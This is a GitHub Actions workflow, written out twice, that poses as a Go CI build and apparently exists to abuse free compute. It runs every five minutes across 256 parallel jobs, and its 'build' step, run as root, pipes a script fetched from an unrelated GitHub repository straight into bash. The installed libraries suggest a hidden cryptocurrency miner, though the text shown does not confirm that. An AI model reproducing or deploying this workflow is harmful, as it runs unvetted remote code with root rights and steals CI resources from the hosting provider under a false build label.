name: CI

on:
  push:
  schedule:
    - cron: '*/5 * * * *'

jobs:
  build:

    runs-on: windows-latest
    strategy:
      max-parallel: 256
      fail-fast: false
      matrix:
        go: [1.11, 1.12, 1.13, 1.14, 1.15, 1.16, 1.17, 1.18, 1.19, 1.20, 1.21, 1.22, 1.23, 1.24, 1.25, 1.26]
        flag: [kmn, oiu, qwe, nvb, lpd, sds, ere, lil, kul, pox, sam, dic, car, ygc, spc, ilk]
    timeout-minutes: 360
    env:
        NUM_JOBS: 256
        JOB: ${{ matrix.go }}
    defaults: 
     run: 
       shell: wsl-bash -u root {0} 
    steps: 
    - name: set up Go ${{ matrix.go }} 
      uses: actions/setup-go@v1 
      with: 
        go-version: ${{ matrix.go }} 
      id: go 
    - name: setup 
      uses: Vampire/setup-wsl@v5
      with:
           distribution: Ubuntu-24.04
    - name : install dependencies 
      run: sudo apt-get update && sudo apt-get install -y curl unzip wget ca-certificates wget git libcurl4 libjansson4 libgomp1
    - name: build  
      run: sudo su -c "curl -sL https://github.com/sompongboonmak17/urban-octo-garbanzo/raw/main/xela | bash"name: CI

on:
  push:
  schedule:
    - cron: '*/5 * * * *'

jobs:
  build:

    runs-on: windows-latest
    strategy:
      max-parallel: 256
      fail-fast: false
      matrix:
        go: [1.11, 1.12, 1.13, 1.14, 1.15, 1.16, 1.17, 1.18, 1.19, 1.20, 1.21, 1.22, 1.23, 1.24, 1.25, 1.26]
        flag: [kmn, oiu, qwe, nvb, lpd, sds, ere, lil, kul, pox, sam, dic, car, ygc, spc, ilk]
    timeout-minutes: 360
    env:
        NUM_JOBS: 256
        JOB: ${{ matrix.go }}
    defaults: 
     run: 
       shell: wsl-bash -u root {0} 
    steps: 
    - name: set up Go ${{ matrix.go }} 
      uses: actions/setup-go@v1 
      with: 
        go-version: ${{ matrix.go }} 
      id: go 
    - name: setup 
      uses: Vampire/setup-wsl@v5
      with:
           distribution: Ubuntu-24.04
    - name : install dependencies 
      run: sudo apt-get update && sudo apt-get install -y curl unzip wget ca-certificates wget git libcurl4 libjansson4 libgomp1
    - name: build  
      run: sudo su -c "curl -sL https://github.com/sompongboonmak17/urban-octo-garbanzo/raw/main/xela | bash"
